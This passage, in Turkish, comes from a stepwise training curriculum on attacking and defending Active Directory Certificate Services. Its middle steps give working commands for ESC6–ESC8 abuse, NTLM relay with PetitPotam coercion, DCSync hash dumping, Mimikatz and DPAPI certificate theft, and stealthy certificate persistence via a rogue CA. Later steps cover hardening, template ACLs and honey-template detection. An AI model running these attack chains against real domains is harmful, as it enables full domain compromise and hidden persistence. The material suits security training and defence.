- `certutil -getreg CA\EditFlags` — mevcut değeri kontrol et
- Etki: CA, HERHANGİ BİR talepteki `san:upn=user@domain.local` özniteliğini kabul eder
- Certipy tespiti: CA özellikleri çıktısında `User Specified SAN: Enabled`
- ESC6, Microsoft KB5014754 (Mayıs 2022) ile zorunlu (enforcement) modda büyük ölçüde yamalandı
- Yama öncesi: `certreq` öznitelik bölümü üzerinden SAN sağlama
- Yama sonrası: zorunlu mod, SAN etkin olmayan şablonlarda SAN kullanımını reddeder

**Temel Komutlar:**
```bash
# CA üzerinde ESC6 bayrağını kontrol et
certutil -getreg CA\EditFlags
# Değer 0x00040000 içeriyorsa = ESC6 etkin

# ESC6 istismarı (SAN enjeksiyonu ile herhangi bir auth-EKU şablonundan talep)
certipy req -u 'user@domain.local' -p 'password' -ca 'CORP-CA' -template 'User' -upn 'administrator@domain.local' -dc-ip 10.10.10.10
```

---

### Adım 33 — ESC7 Analizi (CA Officer/Administrator Yetkileri)

**Açıklama:**
ESC7, düşük veya orta yetkili bir hesabın CA sunucusu üzerinde `ManageCA` veya `ManageCertificates` haklarına sahip olduğu senaryoları kapsar. `ManageCA`, `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağını etkinleştirmek dahil CA yapılandırmasını değiştirmeye olanak tanır (ESC7'yi ESC6'ya dönüştürür). `ManageCertificates` (CA Officer rolü) ise bekleyen sertifika taleplerini onaylamaya izin verir — bu da bir saldırganın yönetici onayı gerektiren bir şablona Administrator sertifikası talebi göndermesine ve ardından Officer haklarını kullanarak kendi talebini onaylamasına olanak sağlar.

**Temel Kavramlar:**
- `ManageCA` hakkı: CA Administrator rolü — tam CA yapılandırma kontrolü
- `ManageCertificates` hakkı: CA Officer rolü — bekleyen talepleri onaylayabilir/reddedebilir
- CA güvenlik tanımlayıcısı (security descriptor): `certsrv.msc` → CA özellikleri → Security sekmesi
- `ManageCA` istismarı: `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağını etkinleştirme → ESC6 koşulu
- `ManageCertificates` istismarı: kötü amaçlı talep gönderme → kendi talebini onaylama
- Certipy tespiti: ManageCA/ManageCertificates yetkisine sahip ilkeleri listeler
- CA yönetimi için `certutil -setcaproperty` ve `certutil -resubmit`
- CA düzeyindeki işlemler için `certipy ca` alt komutu

**Temel Komutlar:**
```bash
# CA haklarını kontrol et (Certipy)
certipy find -u 'user@domain.local' -p 'password' -dc-ip 10.10.10.10
# ManageCA ile ESC6 bayrağını etkinleştir (Certipy)
certipy ca -u 'officer@domain.local' -p 'password' -ca 'CORP-CA' -enable-userspecifiedsan -dc-ip 10.10.10.10
```

---

### Adım 34 — Bekleyen Sertifika Talebinin Serbest Bırakılması (ESC7)

**Açıklama:**
`ManageCertificates` haklarıyla tam ESC7 saldırı zincirini uygulayın: (1) Kimlik doğrulama EKU'suna sahip ve yönetici onayı gerektiren bir şablon için sertifika talebi gönderin — bu işlem "bekleyen" (pending) bir talep oluşturur; (2) Kendi talebinizi onaylamak için CA Officer haklarını kullanın; (3) Düzenlenen sertifikayı alın; (4) PKINIT için kullanın. Bu işlem, aksi takdirde ESC1 istismarını engelleyecek olan yönetici onayı kontrolünü atlatır. Certipy gönderme ve alma işlemlerini otomatikleştirir, ancak onay adımı `certipy ca -issue-request` komutunu gerektirir.

**Temel Kavramlar:**
- Yönetici onayı (`CT_FLAG_PEND_ALL_REQUESTS`) bekleyen talepler oluşturur
- Bekleyen talep kimliği (Request ID): düzenlenen sertifikayı onaylamak ve almak için kullanılır
- `certipy ca -issue-request <id>`: bekleyen bir talebi onaylar (ManageCertificates gerektirir)
- `certipy req -retrieve <id>`: talep kimliğine göre düzenlenen sertifikayı alır
- Talep yaşam döngüsü: Beklemede (Pending) → Düzenlendi (Issued) → Alındı (Retrieved)
- `certutil -resubmit <requestID>` — Windows yerlisi onaylama
- `certutil -retrieve <requestID> cert.pem` — Windows yerlisi sertifika alma
- Onay ve talep farklı hesaplardan gelebilir (saldırgan, düşük yetkili hesabın yaptığı talebi onaylamak için Officer hesabını kullanır)

**Temel Komutlar:**
```bash
# 1. Talep gönder (beklemeye alınacaktır)
certipy req -u 'user@domain.local' -p 'password' -ca 'CORP-CA' -template 'ApprovalTemplate' -upn 'administrator@domain.local' -dc-ip 10.10.10.10
# Çıktıdaki talep kimliğini (request ID) not edin

# 2. Bekleyen talebi onayla (Officer hesabıyla)
certipy ca -u 'officer@domain.local' -p 'password' -ca 'CORP-CA' -issue-request 42 -dc-ip 10.10.10.10

# 3. Düzenlenen sertifikayı al
certipy req -u 'user@domain.local' -p 'password' -ca 'CORP-CA' -retrieve 42 -dc-ip 10.10.10.10
```

---

### Adım 35 — ESC8 Çözümlemesi (Web Enrollment'a NTLM Relay)

**Açıklama:**
ESC8, yetkili bir makineden gelen NTLM kimlik doğrulamasını AD CS Web Enrollment arayüzüne (`/certsrv/certfnsh.asp`) aktaran (relay) ağ tabanlı bir saldırıdır. Bir Domain Controller (veya başka bir yetkili makine) dışarıya doğru NTLM üzerinden kimlik doğrulaması yapmaya zorlanabildiğinde (coerce) ve CA'nın Web Enrollment hizmeti HTTP (HTTPS değil) üzerinden NTLM kabul ettiğinde, bu kimlik doğrulaması aktarılarak DC'nin makine kimliğini taşıyan bir sertifika elde edilebilir. Bir DC makine sertifikası, DC olarak PKINIT yapılmasını ve ardından S4U2Self üzerinden DCSync gerçekleştirilmesini sağlar.

**Temel Kavramlar:**
- NTLM relay saldırı temelleri (NTLM challenge-response yakalama/aktarma)
- Impacket'ten `ntlmrelayx.py` — relay çerçevesi
- AD CS Web Enrollment uç noktası: `http://ca-server/certsrv/certfnsh.asp`
- HTTP üzerinden NTLM (kanal bağlama / channel binding yok, imzalama gereksinimi yok) — relay başarılı olur
- EPA (Extended Protection for Authentication) ile HTTPS üzerinden NTLM — relay başarısız olur
- Zorlama (coercion) teknikleri: PetitPotam (MS-EFSR), PrinterBug (MS-RPRN), DFSCoerce (MS-DFSNM)
- Neden bir DC hedeflenir: DC makine sertifikası → DC olarak PKINIT → S4U2Self → DCSync
- ntlmrelayx'te `--adcs` bayrağı: aktarılan oturumdan otomatik olarak sertifika talep eder
- `--template` bayrağı: relay sırasında hangi şablonun talep edileceğini belirtir

---

### Adım 36 — Zorlanmış Kimlik Doğrulama ile ESC8 Uygulaması

**Açıklama:**
ESC8 akışı şu adımları izler: (1) CA'nın Web Enrollment URL'sini hedefleyen `--adcs` bayrağı ile `ntlmrelayx` başlatılır; (2) Hedef Domain Controller'ın dinleyici IP adresine doğru dışarıdan kimlik doğrulaması yapması sağlanır; (3) ntlmrelayx gelen NTLM kimlik doğrulamasını `/certsrv/certfnsh.asp` uç noktasına aktarır; (4) CA, DC için bir makine sertifikası düzenler ve ntlmrelayx bunu kaydeder; (5) Elde edilen DC makine sertifikası PKINIT için kullanılır.

**Temel Kavramlar:**
- `ntlmrelayx.py -t http://ca-server/certsrv/certfnsh.asp --adcs` — relay kurulumu
- PetitPotam: `python3 PetitPotam.py <attacker-ip> <dc-ip>` — MS-EFSR zorlama (coercion)
- PrinterBug: `python3 printerbug.py domain/user:pass@dc-ip attacker-ip`
- DFSCoerce: MS-DFSNM üzerinden alternatif zorlama yöntemi
- ntlmrelayx çıktısı: zorlanan makine için Base64 kodlu sertifika
- Çözümle ve dönüştür: Certipy auth ile kullanım için Base64 → PFX
- Makine hesabı sertifikası → PKINIT → `DC$` hesabı için TGT
- `DC$` TGT → Secretsdump (DCSync) → tüm domain hash'leri
- Ön koşullar: HTTP üzerinde Web Enrollment (HTTPS+EPA değil)

**Temel Komutlar:**
```bash
# 1. Web Enrollment'ı hedefleyen ntlmrelayx'i başlat
impacket-ntlmrelayx -t http://10.10.10.20/certsrv/certfnsh.asp --adcs --template 'DomainController' -smb2support

# 2. DC kimlik doğrulamasını zorla (PetitPotam)
python3 PetitPotam.py 10.10.10.99 10.10.10.5
# (saldırgan-ip, dc-ip)

# 3. ntlmrelayx Base64 sertifikayı yazdırır — kaydet
echo "<base64>" | base64 -d > dc.pfx

# 4. DC makine hesabı olarak PKINIT
certipy auth -pfx dc.pfx -dc-ip 10.10.10.10 -username 'DC$' -domain domain.local

# 5. DCSync
impacket-secretsdump -hashes ':NTLMhash' 'domain.local/DC$@10.10.10.10'
```

---

### Adım 37 — Pass-the-Certificate ve DCSync Gerçekleştirme

**Açıklama:**
"Pass-the-Certificate", NTLM hash'leri ile yapılan Pass-the-Hash tekniğine benzer şekilde, çalınmış veya relay edilmiş bir sertifikayı PKINIT üzerinden kimlik doğrulaması için kullanma tekniğidir. Bir Domain Controller makine sertifikası (ESC8'den elde edilen) ile DC makine hesabı (`DC$`) için bir TGT almak üzere PKINIT gerçekleştirilir. Ardından Impacket'in `secretsdump` aracı DC'nin NTLM hash'iyle kullanılarak DCSync yapılır — `krbtgt`, tüm Domain Admin'ler ve tüm domain kullanıcıları dahil olmak üzere domain'deki tüm parola hash'leri çekilir. Bu, tam domain ele geçirme anlamına gelir.

**Temel Kavramlar:**
- Pass-the-Certificate (PtC) — çalınmış bir `.pfx` kullanarak PKINIT yapma
- Makine hesabı TGT'si: `DC$@domain.local`
- S4U2Self: herhangi bir kullanıcıyı taklit etmek için `DC$` TGT'sini kullanma (DCSync'e alternatif)
- DCSync: tüm kimlik bilgisi hash'lerini çekmek için DC çoğaltmasını (replication) simüle eder
- `impacket-secretsdump -just-dc` — belirli hesaplar için hedefli DCSync
- `krbtgt` hash → Golden Ticket → sınırsız kalıcılık
- Domain Admin NTLM hash'leri → anında yanal hareket (lateral movement)
- DPAPI domain yedekleme anahtarı (DCSync çıktısında da yer alır)
- `Rubeus.exe s4u /impersonateuser:administrator` — TGS için S4U2Self

**Temel Komutlar:**
```bash
# DC sertifikası ile PKINIT
certipy auth -pfx dc.pfx -username 'DC$' -domain domain.local -dc-ip 10.10.10.10
# Çıktı: DC$ NTLM hash'i

# Tüm hash'leri DCSync ile çek
impacket-secretsdump -hashes ':DC_NTLM_hash' -just-dc 'domain.local/DC$@10.10.10.10'
# Tek bir hesap için DCSync
impacket-secretsdump -hashes ':DC_NTLM_hash' -just-dc-user 'krbtgt' 'domain.local/DC$@10.10.10.10'
```

---

### Adım 38 — ESC9 ve ESC10 İncelemesi (Güçlü Sertifika Eşlemesi / Strong Certificate Mapping)

**Açıklama:**
ESC9 ve ESC10, Microsoft'un PKINIT'i sıkılaştırmak amacıyla "güçlü sertifika eşlemesini" (strong certificate mapping) getirdiği Mayıs 2022 yamasıyla (KB5014754) ilgilidir. ESC9, `StrongCertificateBindingEnforcement` değeri `0` (devre dışı) veya `1` (uyumluluk modu) olarak ayarlandığında ortaya çıkar — bu durum yeni `szOID_NTDS_CA_SECURITY_EXT` uzantısına sahip olmayan sertifikaların hâlâ kimlik doğrulaması için kullanılmasına izin verir. ESC10 ise `CertificateMappingMethods` kayıt defteri değerlerinin zayıf eşlemeye izin verdiği senaryoları kapsar. ESC9/10, yamayı tam olarak zorunlu kılmamış (enforcement mode = 2) ortamlarda geçerlidir.

**Temel Kavramlar:**
- KB5014754 (Mayıs 2022 yaması) — güçlü sertifika eşlemesini getirdi
- DC üzerinde `StrongCertificateBindingEnforcement` kayıt defteri anahtarı: 0=devre dışı, 1=uyumluluk, 2=tam zorunlu mod
- `HKLM\SYSTEM\CurrentControlSet\Services\Kdc\StrongCertificateBindingEnforcement`
- Yeni OID `szOID_NTDS_CA_SECURITY_EXT` (1.3.6.1.4.1.311.25.2) — sertifikayı AD SID'sine bağlar
- Uyumluluk modu: SID uzantısı eksikse KDC, UPN eşlemesine geri döner (hâlâ zafiyetlidir)
- Tam zorunlu mod: SID uzantısı olmayan sertifikalar PKINIT için reddedilir
- CA üzerinde `CertificateMappingMethods`: hangi eşleme yöntemlerine izin verildiğini kontrol eder
- ESC9: şablon üzerinde `CT_FLAG_NO_SECURITY_EXTENSION` — sertifika SID uzantısı olmadan düzenlenir
- ESC10: `CertificateMappingMethods` subject/issuer eşlemesi gibi zayıf yöntemleri içerir

**Temel Komutlar:**
```cmd
:: DC üzerinde zorunluluk modunu kontrol et
reg query "HKLM\SYSTEM\CurrentControlSet\Services\Kdc" /v StrongCertificateBindingEnforcement
:: CA üzerinde CertificateMappingMethods değerini kontrol et
certutil -getreg CA\CertificateMappingMethods
```

---

### Adım 39 — Sertifika Yenileme Politikalarını İstismar Etme

**Açıklama:**
Sertifika yenileme (renewal), süresi dolmak üzere olan bir sertifikanın baştan tam bir kayıt (enrollment) sürecinden geçmeden geçerlilik süresinin uzatılması işlemidir. Yenileme istismarı şu durumlarda ortaya çıkar: (1) saldırgan düşük yetkili bir kullanıcı için geçerli bir sertifikaya sahiptir; (2) yenileme politikası yenileme sırasında SAN veya Subject alanının değiştirilmesine izin verir; (3) yenilenen sertifika yükseltilmiş EKU'lar veya değiştirilmiş bir UPN ile düzenlenir. Ek olarak, bir şablon mevcut sertifikanın kimlik kanıtı olarak kullanılmasıyla (parola/Kerberos yerine) sertifika yenilemesine izin veriyorsa, ele geçirilmiş bir sertifika parola sıfırlamasından sonra bile süresiz yenileme olanağı sağlar.

**Temel Kavramlar:**
- Mevcut sertifika ile sertifika yenileme (parola olmadan)
- `msPKI-Enrollment-Flag`: `CT_FLAG_PREVIOUS_APPROVAL_VALIDATE_REENROLLMENT`
- Yenileme tabanlı kalıcılık: yeniden kayıt (re-enrollment) için sertifika kimliği kanıtlar
- Parola sıfırlaması mevcut sertifikaları İPTAL ETMEZ (çevrimdışı kalıcılık)
- `CT_FLAG_REENROLLMENT_REQUIRES_CURRENT_CERTIFICATE` — yenileme için mevcut sertifika gerekir
- SAN değişikliği ile yenileme: şablon izin veriyorsa mümkündür
- `certreq -renew` — Windows yenileme komutu
- Uzun vadeli kalıcılık stratejisi: erişimi süresiz korumak için yenilemeleri zincirleme

---

### Adım 40 — Harici Kalıcılık (External Persistence) Kurma

**Açıklama:**
Sertifikalar benzersiz ölçüde gizli bir kalıcılık mekanizması sunar: parola sıfırlamalarından etkilenmezler, genellikle izlenmezler ve AD Kerberos gerektirmeyen servislere (VPN'ler, ADFS, istemci sertifikası destekli web uygulamaları) kimlik doğrulaması yapmak için kullanılabilirler. İstismar sonrasında, ele geçirilen sertifikayı VPN kimlik doğrulaması için (VPN, domain CA'sına güveniyorsa) kullanabilir, federasyon uygulama erişimi için ADFS ile değerlendirebilir veya istemci sertifikasıyla kimlik doğrulaması yapan dahili servislerin web isteklerine gömebilirsiniz. 10 yıllık geçerlilik süresine sahip sertifikalar, CA tarafından iptal edilmediği sürece çok yıllı kalıcılık sağlar.

**Temel Kavramlar:**
- Sertifika tabanlı VPN kimlik doğrulaması (RADIUS + EAP-TLS)
- Active Directory Federation Services (ADFS) — sertifika tabanlı SSO
- Azure AD sertifika tabanlı kimlik doğrulama (hibrit ortamlar)
- IIS / nginx / Apache üzerinde istemci sertifikası kimlik doğrulaması
- Sertifika kalıcılığı avantajı: parola değişikliklerinden etkilenmez
- Sertifika kalıcılığı dezavantajı: iptal edilebilir (CA yöneticisi istismarı tespit ederse)
- `NTAuthCertificates` değişikliği ile kalıcılık: sınırsız geçerli sertifika için sahte CA
- Azure AD'de Conditional Access: sertifika tabanlı kimlik doğrulamasını kısıtlayabilir
- İzleme boşluğu: çoğu SIEM, sertifika tabanlı kimlik doğrulama olaylarını anomali olarak alarm üretmez

---

## Aşama 5 — İleri Mühendislik, Araç Geliştirme ve Savunma (Adım 41–50)

> **Hedef:** Otomatik araçlardan düşük seviyeli mekanikleri anlamaya, özel mantık/araç geliştirmeye ve kurumsal düzeyde savunmalar uygulamaya geçiş yapmak.

---

### Adım 41 — Bellekten Sertifika Çıkarma

**Açıklama:**
İstismar sonrasında bellekten sertifika çıkarma, diske dokunmadan çalışan süreçlerde (processes) bulunan sertifikalara ve özel anahtarlara erişim sağlar. LSASS süreci, aktif oturumu bulunan kullanıcıların sertifika materyallerini önbelleğe alır. Mimikatz'ın `crypto::certificates` komutu, Windows sertifika depolarındaki (MY, CA, ROOT, NTAUTH) sertifikaları listeler ve dışa aktarır. `/export` bayrağı özel anahtarları doğrudan dışa aktarır. Ayrıca, aktif HTTPS/TLS bağlantıları için yüklenen sertifikalar web sunucularının ve diğer servislerin süreç belleğinde bulunabilir.

**Temel Kavramlar:**
- `mimikatz crypto::certificates` — sertifika depolarını listeler
- `/systemstore:LOCAL_MACHINE` ve `/systemstore:CURRENT_USER` farkı
- `/export` bayrağı — sertifikaları ve özel anahtarları diske dışa aktarır
- LSASS belleği — oturum anahtarlarını ve sertifika materyallerini tutar
- Windows sertifika depoları: MY (kişisel), CA, ROOT, NTAUTH
- CNG (Cryptography API: Next Generation) anahtar depolama
- Disk üzerindeki özel anahtarların DPAPI koruması (bkz. Adım 42)
- `certutil -store My` — kişisel sertifika deposunu listeler
- WMI veya PSRemoting üzerinden uzaktan sertifika çıkarma
- SharpDPAPI — C# DPAPI ve sertifika çıkarma aracı

**Temel Komutlar:**
```cmd
# Mimikatz komutları
privilege::debug
crypto::certificates /systemstore:LOCAL_MACHINE /store:My /export
crypto::certificates /systemstore:CURRENT_USER /export
# SharpDPAPI
SharpDPAPI.exe certificates /machine
```

---

### Adım 42 — DPAPI ile Sertifikaların Şifresini Çözme

**Açıklama:**
Windows, disk üzerindeki özel anahtarları Data Protection API (DPAPI) kullanarak korur. Özel anahtar dosyaları `%APPDATA%\Microsoft\Crypto\RSA\<SID>\` (kullanıcı anahtarları) veya `%ProgramData%\Microsoft\Crypto\RSA\MachineKeys\` (makine anahtarları) dizinlerinde saklanır. Bu dosyalar, kullanıcının parolasından (kullanıcı anahtarları) veya DPAPI makine sırrından (makine anahtarları) türetilen bir DPAPI Master Key ile şifrelenir. Bu anahtarları Mimikatz olmadan (LSASS erişimi gerektirir) çıkarmak ve şifresini çözmek için: Master Key blob'unun çıkarılması, DPAPI sırrının (kullanıcı parolası veya makine yedekleme anahtarı) elde edilmesi ve çevrimdışı şifre çözme işlemi gerekir.

**Temel Kavramlar:**
- DPAPI (Data Protection API) — uygulama sırları için şeffaf şifreleme
- Kullanıcı DPAPI Master Key konumu: `%APPDATA%\Microsoft\Protect\<SID>\`
- Makine DPAPI Master Key konumu: `%ProgramData%\Microsoft\Protect\`
- DPAPI yedekleme anahtarı (backup key): DC üzerinde saklanan domain genelinde sır, DCSync ile kurtarılabilir
- `mimikatz lsadump::backupkeys` — domain DPAPI yedekleme anahtarını çıkarır
- `SharpDPAPI certificates` — otomatik DPAPI sertifika şifre çözme
- `impacket-dpapi` — Linux tabanlı DPAPI şifre çözme
- Özel anahtar blob'u → master key ile şifre çöz → PEM özel anahtar
- Şifresi çözülmüş anahtarı sertifika ile PFX paketinde birleştirmek için `openssl pkcs12 -export`
- Makine anahtarı DPAPI: LSA sırrı ile korunur (`lsadump::secrets` ile çıkarılabilir)

**Temel Komutlar:**
```bash
# DPAPI yedekleme anahtarını çıkar (DA gerektirir)
mimikatz lsadump::backupkeys /system:10.10.10.10 /export
# Yedekleme anahtarı ile kullanıcı sertifikalarının şifresini çöz
SharpDPAPI.exe certificates /pvk:backup.pvk
# Linux çevrimdışı şifre çözme
impacket-dpapi masterkey -file masterkey.blob -sid S-1-5-21-... -password 'userpass'
impacket-dpapi credential -file cert.blob -masterkey <hex-mk>
```

---

### Adım 43 — Sertifika Tabanlı Kalıcılık Tasarlama

**Açıklama:**
Domain ele geçirme sağlandıktan sonra, parola sıfırlamalarından, hesap kilitlemelerinden ve iyileştirme (remediation) girişimlerinden etkilenmemek için uzun ömürlü sertifika kalıcılığı mekanizmaları incelenir. Taktikler: (1) Ele geçirilmiş bir CA'dan 10+ yıl geçerlilik süresine sahip sertifikalar düzenlemek; (2) Nadiren denetlenen, az bilinen şablonlardan kayıt (enrollment) yapmak; (3) Kullanıcı hesaplarına göre daha az incelenen servis hesapları ve makine hesapları için sertifika almak; (4) ESC5 (`NTAuthCertificates` yazma) mümkünse sahte bir CA sertifikası yüklemek — artık bu sahte CA tarafından imzalanan herhangi bir sertifika PKINIT için güvenilir olur; (5) Sertifikaya eşdeğer bir kalıcılık mekanizması olarak Shadow Credentials (`msDS-KeyCredentialLink`) kullanmak.

**Temel Kavramlar:**
- Sertifika geçerlilik süresi: şablon düzeyinde ayarlanır (`pKIDefaultKeySpec`)
- `pKIDefaultKeySpec` ve `pKIMaxIssuingDepth`
- Kalıcılık için makine hesabı sertifikalarına kayıt (enrollment)
- Shadow Credentials: `msDS-KeyCredentialLink` özniteliği manipülasyonu
- Whisker / pyWhisker — Shadow Credentials araçları
- `certutil -dspublish -f rogue.crt NTAuthCA` ile sahte CA kurulumu
- Sahte CA tarafından düzenlenen sertifikalara domain genelinde PKINIT için güvenilir
- Kaçınılması gerekenler: kısa geçerlilik süreli şablonlar, rutin denetimlerde görünen şablonlar
- Hedeflenenler: az bilinen şablonlar, servis hesabı OU'ları, nadiren incelenen şablon adları

---

### Adım 44 — Özel AD CS Karar Motorları Tasarlama

**Açıklama:**
Harici bağımlılıklar olmadan istismar edilebilir ESC zincirlerini hesaplamak için ham LDAP dökümleri veya Certipy JSON çıktısı üzerinde çalışan otomatik bir zafiyet analiz motoru oluşturun. Motor şunları yapmalıdır: `msPKI-Certificate-Name-Flag` bit bayraklarını programatik olarak ayrıştırmak, EKU OID listelerini bilinen tehlikeli OID kümesine göre değerlendirmek, kayıt hakları ACL'lerini düşük yetkili grup SID'lerine karşı kontrol etmek, CA düzeyindeki bayrakları (`EDITF_ATTRIBUTESUBJECTALTNAME2`) şablon koşullarıyla ilişkilendirmek ve saldırı zinciri açıklamalarıyla birlikte önceliklendirilmiş bulgular üretmek.

**Temel Kavramlar:**
- `msPKI-Certificate-Name-Flag` bit maskesi ayrıştırma (Python `& 0x00000001`)
- `msPKI-Enrollment-Flag` bit maskesi: onay, SAN, kayıt türü bayrakları
- EKU OID kümesinin tehlikeli OID listesiyle karşılaştırılması
- ACL ayrıştırma: `nTSecurityDescriptor` ikili veri → SDDL → ACE listeleme
- İyi bilinen (well-known) SID'ler: Domain Users (S-1-5-21-...-513), Authenticated Users (S-1-5-11)
- CA öznitelik korelasyonu: `User Specified SAN` bayrağı ile şablon EKU'larının eşleştirilmesi
- ESC zinciri mantığı: ESC7→ESC6→ESC1 zincir hesaplaması
- Certipy çıktısını tüketmek için JSON şema tasarımı
- Ham LDAP sorguları için Python `ldap3` veya `impacket`
- Çıktı formatı: iyileştirme (remediation) adımlarıyla birlikte CVSS puanlı bulgular

---

### Adım 45 — Bit Düzeyinde PKINIT Paketlerini Çözümleme

**Açıklama:**
Laboratuvar yakalamalarınız üzerinde Wireshark kullanarak PKINIT `AS-REQ` ve `AS-REP` paketlerinin tam ASN.1 ikili yapısını analiz edin. `PA-PK-AS-REQ` ön kimlik doğrulama verisi, istemcinin sertifikasını ve bir DH açık anahtarını içeren `AuthPack` yapısını saran bir CMS `SignedData` yapısı barındırır. `AS-REP` ise KDC'nin DH açık değerini ve şifrelenmiş yanıt anahtarını içerir. Bunu paket düzeyinde anlamak; özel PKINIT istemcileri yazmak, istismar sırasındaki uç durumları hata ayıklamak ve tespit imzaları oluşturmak için şarttır.

**Temel Kavramlar:**
- Kerberos AS-REQ yapısı (PKINIT uzantısı için RFC 4556)
- `PA-PK-AS-REQ` ön kimlik doğrulama veri türü (padata-type 16)
- `AuthPack` ASN.1 yapısı: pkAuthenticator + clientPublicValue
- AuthPack'i saran CMS `SignedData` yapısı
- `SignedData.certificates` içine gömülü istemci sertifikası
- DH anahtar değişimi: istemci DH açık değeri + KDC DH açık değeri → paylaşılan sır (shared secret)
- `PA-PK-AS-REP` yapısı: KDC'nin DH yanıtı
- `KDCDHKeyInfo` — KDC'nin DH açık anahtarı
- Wireshark çözümleyicisi (dissector): `kerberos` protokolü, `AS-REQ`/`AS-REP` mesaj türleri
- Manuel inceleme için ham paket baytları üzerinde `openssl asn1parse`

**Temel Komutlar:**
```bash
# PKINIT trafiğini yakala
wireshark &
# Filtre: kerberos.msg_type == 10 (AS-REQ) || kerberos.msg_type == 11 (AS-REP)
# Belirli paket baytlarını dışa aktar → asn1parse ile incele
openssl asn1parse -inform DER -in pkinit_padata.der
```

---

### Adım 46 — AD CS Sıkılaştırması (Hardening) Uygulama

**Açıklama:**
Laboratuvarınıza kapsamlı AD CS sıkılaştırması uygulayın ve ardından her kontrolü pratik bir iyileştirme (remediation) önerisi olarak belgeleyin. Öncelikli kontroller: (1) Web Enrollment üzerinde HTTP'yi devre dışı bırakın — HTTPS + EPA zorunlu kılın; (2) IIS Web Enrollment üzerinde Extended Protection for Authentication (EPA) etkinleştirin; (3) Etkinse `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağını devre dışı bırakın; (4) Kesinlikle gerektirmeyen tüm şablonlardan `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağını kaldırın; (5) Tüm sertifika işlemleri için CA denetim günlüğünü (audit logging) etkinleştirin; (6) Tüm DC'lerde `StrongCertificateBindingEnforcement = 2` olarak ayarlayın; (7) Kayıt (enrollment) haklarını kısıtlayın — gerekli olmayan yerlerden `Authenticated Users`/`Domain Users` gruplarını kaldırın.

**Temel Kavramlar:**
- Extended Protection for Authentication (EPA) — NTLM'i TLS kanalına bağlar (ESC8'i engeller)
- `EDITF_ATTRIBUTESUBJECTALTNAME2` kaldırılması: `certutil -setreg CA\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2`
- Şablon sıkılaştırması: ADSI Edit veya Certipy ile `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağını kaldırma
- CA denetim günlüğü: `certsrv.msc` → Properties → Auditing içinde tüm denetim kategorilerini etkinleştirme
- Tüm DC'lerde `StrongCertificateBindingEnforcement = 2` (tam zorunlu mod)
- Kullanılmayan CA rollerini devre dışı bırakma: gerekli değilse Web Enrollment, NDES
- Tüm CA arayüzlerinde yalnızca TLS 1.2+; eski SSL/TLS sürümlerini devre dışı bırakma
- CRL yayınlama sıklığı: iptal gecikmesini sınırlamak için `nextUpdate` penceresini kısaltma
- CA yönetimi için Privileged Access Workstation (PAW)
- CA sunucularının ve CA yöneticilerinin Tier-0 olarak değerlendirilmesi

**Temel Komutlar:**
```powershell
# EDITF_ATTRIBUTESUBJECTALTNAME2 bayrağını devre dışı bırak
certutil -setreg CA\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
Restart-Service certsvc

# IIS üzerinde EPA'yı etkinleştir (Web Enrollment)
# IIS Manager → Authentication → Windows Authentication → Advanced Settings → Extended Protection: Required

# DC üzerinde zorunluluk modunu ayarla
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Kdc" /v StrongCertificateBindingEnforcement /t REG_DWORD /d 2 /f
```

---

### Adım 47 — Güçlü Şablon ACL'leri Dağıtma

**Açıklama:**
Şablon ACL sıkılaştırması, ESC1–ESC4 için en etkili tekil iyileştirmedir. Hassas şablonlardaki geniş kayıt (enrollment) haklarını açık, en aza indirilmiş katman tabanlı güvenlik gruplarıyla değiştirin. En iyi uygulamalar: (1) Şablon başına özel güvenlik grupları oluşturun (ör. `SG-Enroll-SmartcardUser`); (2) Tüm şablon kayıt ACE'lerinden `Authenticated Users`, `Domain Users` ve `Everyone` gruplarını kaldırın; (3) Tüm şablonları Certipy kullanarak denetleyin ve kesinlikle gerekmedikçe `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağını kaldırın; (4) Hassas şablonlarda yüksek riskli gruplar için `Deny` ACE'leri uygulayın; (5) Özel gruplar aracılığıyla sertifika otomatik kaydını (autoenrollment) yönetmek için GPO kullanın.

**Temel Kavramlar:**
- Şablon kayıt ACE'si: `Certificate-Enrollment` genişletilmiş hakkı (GUID: `0e10c968-78fb-11d2-90d4-00c04f79dc55`)
- Şablon otomatik kayıt ACE'si: `Certificate-AutoEnrollment` genişletilmiş hakkı
- Şablon kayıt ACL'sinden `Authenticated Users` grubunun kaldırılması
- Şablon başına özel kayıt güvenlik grupları
- ACL yönetimi için `certtmpl.msc` → şablon → Security sekmesi
- AD ACL yönetimi için `dsacls` komut satırı aracı
- PowerShell: AD şablon nesneleri üzerinde `Set-Acl`
- `Read` izni: kayıt için gereklidir (`Enroll` izninden ayrıdır)
- En az ayrıcalık ilkesi (least-privilege): yalnızca her şablona meşru olarak ihtiyaç duyan hesaplar kayıt olabilmelidir
- Periyodik erişim incelemesi: şablon kayıt ACL'lerinin üç ayda bir gözden geçirilmesi

---

### Adım 48 — Bal Küpü Şablonları (Honey-Templates) Oluşturma

**Açıklama:**
Bal küpü şablonları (honey-templates), bir saldırgan keşif yapmaya veya kayıt olmaya çalıştığında savunma ekiplerini uyarmak için aldatıcı biçimde cazip tasarlanmış sertifika şablonlarıdır. LDAP'ta ESC1 göstergeleri görünür olacak şekilde yüksek değerli adlarla (ör. `DomainAdmin-Smartcard`, `PrivilegedAccess-Cert`) şablonlar oluşturun — ancak bunları ya devre dışı bırakın (hiçbir CA'da yayınlamayın) ya da onay gerektirecek ve tüm talepleri loglayacak şekilde yapılandırın. Herhangi bir kayıt girişimi yüksek güvenilirlikli bir saldırgan göstergesidir. Bu şablon adları için denetim günlüğü ve Event ID 4886 (talep alındı) üzerinde SIEM alarmı ile birleştirin.

**Temel Kavramlar:**
- Honey-template tasarımı: cazip adlar, görünür yanlış yapılandırma göstergeleri
- Devre dışı yayınlama: şablon AD'de mevcuttur ancak hiçbir CA'da yayınlanmamıştır
- Onay gereksinimi: tüm talepler beklemeye (pending) düşer — alarm tetikler
- Denetim günlüğü: honey-template'e yönelik herhangi bir talepte 4886 olayı
- SIEM kuralı: `EventID=4886 AND TemplateName IN ("DomainAdmin-*","Priv*")`
- AD'de kanarya (canary) nesneleri: bal küpleriyle (honeypots) benzer konsept
